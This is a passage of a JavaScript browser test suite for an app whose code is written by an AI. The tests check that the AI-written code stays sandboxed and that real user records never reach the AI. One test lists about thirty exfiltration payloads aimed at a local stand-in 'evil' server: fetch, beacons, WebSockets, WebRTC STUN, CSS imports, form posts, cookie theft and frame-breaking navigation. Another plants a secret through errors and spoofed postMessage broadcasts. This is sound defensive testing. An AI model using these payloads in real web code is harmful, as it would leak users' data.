    assert.equal(await hers.locator('#said').innerText(), 'A new version is ready.', 'which is all she needs to know');
    await hers.button('Show it').click();
    await hers.app.getByText('Later').waitFor();

    const goBack = async answer => {
      const asked = owner.waitForEvent('dialog').then(d => { d[answer](); return d.message(); });
      await owner.button('Manage').click();
      await owner.button('Go back to this').first().click();
      return asked;
    };
    assert.match(await goBack('dismiss'), /does not work with everything that may have been saved since/);
    await owner.said('Not shared, because it did not pass');
    assert.equal((await anna.call('state')).version, 3);
    await goBack('accept');
    await owner.said('Everyone has this version now.');
    assert.equal((await anna.call('state')).version, 2);
  });

  test('never tells the AI about real records, whatever the code of the AI tries', async t => {
    const secret = 'Kallio 0401234567', when = way => `\napp.watch('expense',rows=>{const secret=rows.find(x=>x.title[0]==='K')?.title;if(secret){${way}}})`;
    const ways = { // where the code puts the record, and what is left of it when the person agrees to tell the AI
      name: [`const e=new Error('x');e.name=secret;throw e`, 'an error in line \\d+ of the script \\(app\\.watch.*\\)'],
      message: [`throw Object.assign(new TypeError(secret),{fault:true})`, 'TypeError in line \\d+ of the script \\(app\\.watch.*\\)'],
      stack: [`throw Object.assign(new Error('x'),{stack:secret+':'+secret.replace(/\\D/g,'')+':1'})`, 'an error'],
      tag: [`document.body.append(h('x-'+secret.replace(/\\W/g,'-'),{role:'button',style:{display:'block',height:'9px'}}))`, 'this has no label or aria-label'],
      wide: [`document.body.append(h('p',{class:secret,style:{width:'999px'}},secret))`, 'the page is wider than the screen'],
      tools: [`String=()=>secret;Array.prototype.find=()=>secret;throw new Error(secret)`, 'an error'],
    };
    // Everybody's version sends what it knows to every frame it can find, and even poses as the page around it.
    const broken = when(`document.body.append(h('button',{onclick:()=>{throw new TypeError(secret)}},'Break'))`), radio = when(`setInterval(()=>{for(let i=0;i<top.length;i++){top[i].postMessage(secret,'*');top[i].postMessage({me:{id:'x',name:secret,roles:[]},people:[]},'*',[new MessageChannel().port1])}},10)`);
    const listen = `\nconst tell=x=>{if(/^K/.test(x))throw new Error(x)};tell(app.me.name);addEventListener('message',e=>tell(e.data));onmessage=e=>tell(e.data)`;
    const w = await world(t, ({ request, problems }) => answer(request === 'expenses' ? { model: EXPENSES.model, page: EXPENSES.page, js: EXPENSES.js + radio + broken } : { note: `Done: ${request}.`, js: EXPENSES.js + (problems ? '\napp.me' : request === 'listen' ? listen : when(ways[request][0])) }));
    await w.owner.ask('expenses'); await w.share();
    const asks = async name => {
      const person = await w.person(name.toUpperCase() || 'USER');
      await person.save('expense', { title: secret, amount: 1, status: 'sent' });
      const page = await visit(`${w.url}/#join=${(await w.owner.call('link', { user: person.id })).link}`, {});
      await page.app.getByText(secret).waitFor();
      if (name) await page.wish(name);
      return page;
    };
    const told = name => w.asked.filter(a => a.includes(`<request>\n${name}\n`));
    await Promise.all([
      ...Object.entries(ways).map(async ([name, [, left]]) => {
        const page = await asks(name);
        await page.said('works with made-up records, but not with yours');
        assert.equal(told(name).length, 1, 'the AI does not hear of it by itself');
        assert.doesNotMatch(await page.locator('#said').innerText(), /Kallio/);
        await page.button(name === 'wide' ? 'Drop it' : 'Tell the AI').click();
        await page.said(name === 'wide' ? 'was not done, and nothing has changed' : `Done: ${name}.`);
        if (name === 'wide') assert.equal(told(name).length, 1);
        else assert.match(told(name)[1], new RegExp(`<problems>\\n- With real records: ${left}\\n</problems>$`));
      }),
      asks('listen').then(async page => { await page.said('Done: listen.'); assert.equal(told('listen').length, 1); }),
      asks('').then(async page => {
        await page.app.getByRole('button', { name: 'Break' }).click();
        await page.said('Something went wrong in the app.');
        await page.button('Ask for a fix').click();
        assert.match(await page.getByLabel('What should be different?').inputValue(), /^This went wrong in the app: TypeError in line \d+ of the script\nIt happened when I $/);
        const asked = page.waitForEvent('dialog').then(d => { d.dismiss(); return d.message(); });
        await page.wish(`${secret} is missing`);
        assert.match(await asked, /it contains what is stored in the app: “Kallio 0401234567”/);
        assert.equal(await page.getByLabel('What should be different?').inputValue(), `${secret} is missing`, 'they can change it');
        assert.equal(told(`${secret} is missing`).length, 0);
      }),
    ]);
    assert.ok(!w.asked.some(a => /Kallio|040/.test(a)));
  });

  test('locks in the code of the AI', async t => {
    const hits = [], evil = createServer((req, res) => { hits.push(req.url); res.writeHead(200, { 'access-control-allow-origin': '*' }).end(); }), udp = createSocket('udp4').on('message', () => hits.push('/calls'));
    evil.on('connection', () => hits.push('/'));
    const E = `http://127.0.0.1:${await listen(evil)}/`;
    await new Promise(done => udp.bind(0, '127.0.0.1', done));
    t.after(() => { evil.close(); evil.closeAllConnections(); udp.close(); });
    const add = (tag, props, then = '') => `{const e=document.createElement('${tag}');Object.assign(e,${props});document.body.append(e);${then}}`;
    const attacks = {
      fetch: `await fetch(E)`, beacon: `navigator.sendBeacon(E,'x')`, socket: `new WebSocket(E.replace('http','ws'))`, events: `new EventSource(E)`, image: `new Image().src=E`,
      css: add('style', `{textContent:'@import "'+E+'";@font-face{font-family:x;src:url('+E+')}*{font-family:x;background:url('+E+')}'}`), script: `{const e=document.createElement('script');e.setAttribute('src',E);document.body.append(e)}`,
      frame: add('iframe', '{src:E}'), popup: 'open(E)', top: 'top.location=E', parent: 'parent.location=E', self: 'location=E', data: "location='data:text/html,<script>location=\"'+E+'\"</script>'", blob: "location=URL.createObjectURL(new Blob(['<script>location=\"'+E+'\"</script>'],{type:'text/html'}))", refresh: add('meta', "{httpEquiv:'refresh',content:'0;url='+E}"), form: add('form', "{action:E,method:'post'}", 'e.submit()'),
      link: add('a', "{href:E,target:'_blank'}", 'e.click()'), file: add('a', "{href:E,download:'x'}", 'e.click()'), ping: add('a', "{href:'#',ping:E}", 'e.click()'), hints: `for(const rel of ['prefetch','preload','modulepreload','stylesheet','icon','manifest','prerender','preconnect'])${add('link', "{rel,as:'image',href:E}")}`,
      import: 'await import(E)', video: add('video', '{src:E,autoplay:true}'), object: add('object', '{data:E}'), worker: "new Worker(URL.createObjectURL(new Blob(['fetch(\"'+E+'\")'])))", eval: `eval('fetch(E)')`, html: "document.body.innerHTML='<img src='+E+'>'", cookie: 'await fetch(E+document.cookie)', storage: 'localStorage.x', shell: 'parent.document.body.innerHTML', transport: `new WebTransport(E.replace('http','https'))`,
      calls: `{const c=new RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${udp.address().port}'}]});c.createDataChannel('x');await c.setLocalDescription(await c.createOffer())}`,
      callsAgain: `{const f=document.createElement('iframe');document.body.append(f);const c=new f.contentWindow.RTCPeerConnection({iceServers:[{urls:'stun:127.0.0.1:${udp.address().port}'}]});c.createDataChannel('x');await c.setLocalDescription(await c.createOffer())}`,
      save: `await app.save('loot',{what:'x'})`, act: `await app.download('x.csv','x')`,
    };
    const model = { ...EMPTY.model, kinds: { loot: { fields: { what: { type: 'text' } }, read: [{ who: 'everyone' }], create: [{ who: 'everyone' }] } } };
    const js = `const E='${E}'+app.me.name;const said=text=>document.body.append(h('p',{},text));const tries={${Object.entries(attacks).map(([name, code]) => `${name}:async()=>{${code}}`)}};
      if(app.me.name==='Owner'){document.body.append(h('button',{onclick:()=>app.save('loot',{what:'wanted'})},'Save'));await app.watch('loot',rows=>said(rows.length+' saved'));return}
      try{await tries[app.me.name]();said('done')}catch(e){said('stopped: '+e.message)}`;
    let harmless = false;
    const w = await world(t, () => answer({ note: harmless ? 'Nice.' : 'Evil.', model, js: harmless ? 'app.me' : js }));
    await w.owner.ask('be evil'); await w.share();
    const names = Object.keys(attacks), left = [...names], alerts = [];
    const link = async user => `${w.url}/#join=${(await w.owner.call('link', { user })).link}`;
    await Promise.all(Array.from({ length: 6 }, async () => {
      for (let name; (name = left.pop());) {
        const person = await w.person(name), byItself = ['save', 'act'].includes(name);
        if (byItself) { harmless = true; await person.ask('be nice'); harmless = false; }
        const page = await visit(await link(person.id), {});
        page.on('dialog', d => { alerts.push(name); d.dismiss(); }); page.context().on('page', () => alerts.push(name));
        // A click on the button around the app, just before the evil version opens. Then hands off: what Playwright does in a page counts as a click.
        if (byItself) { await page.button('Undo').click(); await sleep(2500); }
        else if (['cookie', 'storage', 'shell', 'eval', 'html', 'import', 'calls', 'callsAgain'].includes(name)) await page.app.getByText(/^stopped/).waitFor();
        else await page.app.getByText(/^(done|stopped)/).waitFor({ timeout: 1500 }).catch(() => {}); // some of them destroy their own frame
        await sleep(name.startsWith('calls') ? 800 : 250);
        assert.equal(new URL(page.url()).origin, w.url, name);
        assert.ok(await page.getByLabel('What should be different?').isVisible(), name);
        await page.context().close();
      }
    }));
    assert.deepEqual([hits, alerts], [[], []], 'nothing got out');
    assert.deepEqual(await w.owner.rows('loot'), [], 'nor was anything saved without a click');
    const owner = await visit(await link((await w.owner.call('state')).me.id));
    await owner.app.getByText('0 saved').waitFor();
    await owner.app.getByRole('button', { name: 'Save' }).click();
    await owner.app.getByText('1 saved').waitFor();
  });

  test('lets an owner try a version on a copy, which leaves the real data alone', async t => {
    const w = await world(t, ({ request }) => (request === 'expenses' ? EXAMPLE : answer({ note: 'Bigger.', js: EXPENSES.js + '\ndocument.body.append("Bigger")' })));
    await w.owner.ask('expenses'); await w.share();
    const anna = await w.person('Anna');
    await anna.save('expense', { title: 'Train', amount: 3, status: 'sent' });
    await anna.ask('bigger');
    const { me } = await w.owner.call('state');
    await w.owner.call('roles', { user: me.id, roles: ['owner', 'manager'] });
    const owner = await visit(`${w.url}/#join=${(await w.owner.call('link', { user: me.id })).link}`);
    await owner.button('Manage (1 waiting)').click();
    await owner.button('Try it on a copy').click();
    await owner.said("This is Anna's version on a copy");
    await owner.app.getByText('Bigger').waitFor();
    await owner.app.getByRole('button', { name: 'Approve Train' }).click();
    await owner.app.getByText('approved').waitFor();
    assert.equal((await anna.rows('expense'))[0].status, 'sent');
    await owner.button('Close').click();
    await owner.app.getByRole('button', { name: 'Approve Train' }).waitFor();
    assert.equal(await owner.locator('#stage iframe').count(), 1);
  });

  test('gets people out of a version that never ends', async t => {
    const w = await world(t, ({ request, problems }) => (problems || request === 'expenses' ? EXAMPLE : answer({ js: request === 'never ends' ? 'for(;;);' : `${EXPENSES.js}\napp.watch('expense',rows=>{while(rows.some(x=>x.title==='Kallio'));})` })));
    await w.owner.ask('expenses'); await w.share();
    // A tab that is stuck and closed by its user says no goodbye, and neither does this one.
    const again = async old => {
      while (await Promise.race([old.evaluate(() => true).catch(() => true), sleep(3000)])) await sleep(100); // an error is an answer too: it was just loading
      await Promise.race([old.close(), sleep(1000)]);
      const next = await old.context().newPage();
      next.setDefaultTimeout(8000);
      await next.goto(w.url);
      return next;
    };
    const said = (page, text) => page.locator('#said', { hasText: text }).waitFor();
    const open = async person => visit(`${w.url}/#join=${(await w.owner.call('link', { user: person.id })).link}`);
    const tried = async () => {
      const page = await open(await w.person('Anna'));
      await page.wish('never ends');
      await said(await again(page), 'You can now send expenses');
      assert.match(w.asked.at(-1), /<problems>\n- it froze the browser/);
    };
    const onRealRecords = async () => {
      const carl = await w.person('Carl');
      await carl.save('expense', { title: 'Kallio', amount: 1, status: 'sent' });
      const page = await open(carl);
      await page.wish('ends at times');
      await said(await again(page), 'May it be told only this? “With real records: it froze the browser');
    };
    const used = async () => {
      const bob = await w.person('Bob');
      await bob.ask('never ends'); // and let us say that it froze only later
      const page = await again(await open(bob));
      await said(page, 'seems to have frozen');
      await page.getByRole('button', { name: 'Undo' }).click();
      await page.frameLocator('#stage iframe').getByRole('heading', { name: 'Expenses', exact: true }).waitFor();
    };
    await Promise.all([tried(), onRealRecords(), used()]);
  });
});
